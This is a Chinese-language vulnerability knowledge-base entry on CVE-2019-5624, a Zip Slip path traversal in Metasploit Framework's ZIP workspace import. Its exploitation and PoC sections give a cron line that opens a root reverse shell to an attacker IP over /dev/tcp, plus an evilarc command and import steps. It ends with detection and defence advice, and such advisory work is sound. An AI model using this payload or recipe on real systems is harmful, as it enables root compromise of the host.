---
id: web-generic-file-upload-metasploit-zip-import-rubyzip-traversal-cron-rce
title: Metasploit Framework ZIP 导入 CVE-2019-5624：Rubyzip 路径遍历（File.join(zip_tmp, e.name) + data.extract(e, target)）以 root 写 cron 反弹 shell RCE
type: scenario
domain: web
path: web/generic/file-upload
technique: metasploit-zip-import-rubyzip-traversal-cron-rce
tags:
- ruby
- rubyzip
- metasploit
- zip-slip
- path-traversal
- arbitrary-write
- cron
- rce
- cve-2019-5624
cve:
- CVE-2019-5624
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1326
  verified_at: '2026-12-16T17:17:53+08:00'
  notes: 已对照原文与唯一图片 img/01.png 核对：MSF zip.rb 的 File.join(@import_filedata[:zip_tmp], e.name) 与 data.extract(e,target) 传 dest_path 跳过 name_safe?、root 解压、cron 内容与 4444/4445 监听及导入步骤、CVE-2019-5624 均与原文一致；无版本区间（未 set affected_versions）；dedup 除自身外均为 new；未执行 PoC。
url: /docs/web/generic/file-upload/web-generic-file-upload-metasploit-zip-import-rubyzip-traversal-cron-rce/
draft: false
kb_aliases:
- CVE-2019-5624
- Metasploit zip 导入 RCE
- MSF 路径遍历写 cron
- metasploit_framework zip.rb 路径遍历
- Rubyzip Metasploit
- Metasploit Framework ZIP import 任意文件写
---

## 一句话结论

Metasploit Framework 的 ZIP 工作区导入功能（`lib/msf/core/db_manager/import/metasploit_framework/zip.rb`）用 `::File.join(@import_filedata[:zip_tmp], e.name)` 作为目标路径、再调用 Rubyzip 的 `data.extract(e, target)`——传入 dest_path 时 Rubyzip 的 `name_safe?` 检查被跳过，条目名里带 `../` 的 ZIP 可以在解压时写到任意路径；MSF 以 root 解压，写一个 `/etc/cron.d/...` 定时任务即可反弹 root shell，即 CVE-2019-5624。

## 原理

- **MSF 导入代码**：
  ```ruby
  data.entries.each do |e|
        target = ::File.join(@import_filedata[:zip_tmp], e.name)
        data.extract(e,target)
  ```
  `File.join` 只做字符串拼接、不解析 `..`；`data.extract(e, target)` 把 `target` 当作 dest_path 传给 Rubyzip 的 `Entry#extract`。
- **Rubyzip 的校验被跳过**：Rubyzip `Entry#extract(dest_path = nil)` 只有 `dest_path.nil?` 时才调 `name_safe?` 检查条目名是否相对、无 `..`；这里显式传了 `target`，所以条目名里的 `../` 直接落到 `target`（`zip_tmp/../../...`）上，实现路径遍历任意文件写。
- **触发条件（导入入口）**：MSF 允许从旧版 MSF 实例导入 ZIP 工作区（Web UI：登录后台 → 新建项目 → 选择 Import → 选择文件 → 导入）。ZIP 里还需要附带一个有效的 MSF 工作区内容（如含扫描结果的 XML），否则 MSF 不会真正解压/处理这个 ZIP 存档。
- **以 root 写 cron 拿 shell**：解压由 root 用户完成，因此把 cron 文件（内容形如 `* * * * * root /bin/bash -c "exec /bin/bash 0</dev/tcp/<attacker>/4444 1>&0 2>&0 0<&196;exec 196<>/dev/tcp/<attacker>/4445; bash <&196 >&196 2>&196"`）通过条目名穿越写到 `/etc/cron.d/`，cron 按分钟执行即反弹 root shell（原文同时监听 4444 与 4445）。

## 触发条件

- 目标 Metasploit Framework 版本未修复 CVE-2019-5624（原文建议更新到最新版）；
- 攻击者可经 MSF Web 后台/接口触发 ZIP 工作区导入，并能让 ZIP 被处理（含有效 MSF 工作区内容）；
- MSF 进程以 root（或高权限）运行，且对 cron 等目标路径有写权限；
- 攻击者可从目标出网连接监听端口。

## 利用步骤

1. 准备要写入的文件内容——如 cron 行：`* * * * * root /bin/bash -c "exec /bin/bash 0</dev/tcp/172.16.13.144/4444 1>&0 2>&0 0<&196;exec 196<>/dev/tcp/172.16.13.144/4445; bash <&196 >&196 2>&196"`。
2. 用 `evilarc` 把该文件以路径穿越条目名（如 `../../../../etc/cron.d/msf`）打入 ZIP。
3. 为 ZIP 添加一个有效的 MSF 工作区（例如包含扫描输出结果的 XML），使 MSF 在导入时真正提取它。
4. 攻击机开两个监听端口（4444、4445）。
5. 登录 MSF 应用后台 → 创建新项目 → 选择 Import → 选择文件 → 选取恶意 ZIP → 点击导入。
6. 导入解压时 root 写入 cron，cron 触发反弹 shell，Getshell。

## PoC

```text
# 1) 恶意文件内容（cron 行，原文示例）
* * * * * root /bin/bash -c "exec /bin/bash 0</dev/tcp/172.16.13.144/4444 1>&0 2>&0 0<&196;exec 196<>/dev/tcp/172.16.13.144/4445; bash <&196 >&196 2>&196"

# 2) 用 evilarc 构造含路径穿越条目名的 zip（示意）
python evilarc.py -o linux -d 4 -p /etc/cron.d <cron文件> msf.zip

# 3) 往 zip 里加入有效 MSF 工作区（XML），使 MSF 导入时解压该 ZIP

# 4) MSF Web 后台：登录 → 新建项目 → Import → 选择该 ZIP → Import
#    解压目标：File.join(zip_tmp, e.name) → zip_tmp/../../../../etc/cron.d/...
#    Rubyzip extract(e, target) 跳过 name_safe? → root 写 cron → 反弹 shell
```

## 变体与关联

- 变体：目标路径换成其它 root 可写且会被执行的路径（`/etc/cron.d/`、`/root/.ssh/authorized_keys`、启动脚本等）；触发入口只要是 MSF 里会调用 Rubyzip `extract(e, target)` 的导入路径都成立。
- 关联：[[web-generic-file-upload-rubyzip-entry-extract-dest-path-pathname-traversal]]（同一 Rubyzip 路径遍历根因与 `Pathname#+` 变体）、[[web-generic-file-upload-crond-path-traversal-rce]]（写 /etc/cron.d 落点）、[[code-analysis-vuln-discovery-default-insecure-archive-extract-api]]（Zip Slip sink 清单）。
- 边界：MSF 已更新到修复版本、MSF 非 root 运行且 cron 目录不可写、或上传的 ZIP 缺少有效 MSF 工作区内容导致不被解压时失效；目标无法出网连接攻击端口时反弹失败（可换其它落点）。

## 检测与防御

- 检测：上传/导入的 zip 条目名含 `../`、绝对路径或 `/etc/cron.d` 等敏感路径；`/etc/cron.d/` 与 MSF 导入目录新文件监控；MSF 日志中 Import ZIP 的来源与用户。
- 防御：升级 Metasploit Framework 到已修复版本；导入解压前校验条目名（拒绝绝对路径与 `..` 并限制在 zip_tmp 内）；以最小权限运行 MSF；限制 MSF 主机的出站连接与 cron 目录写权限。
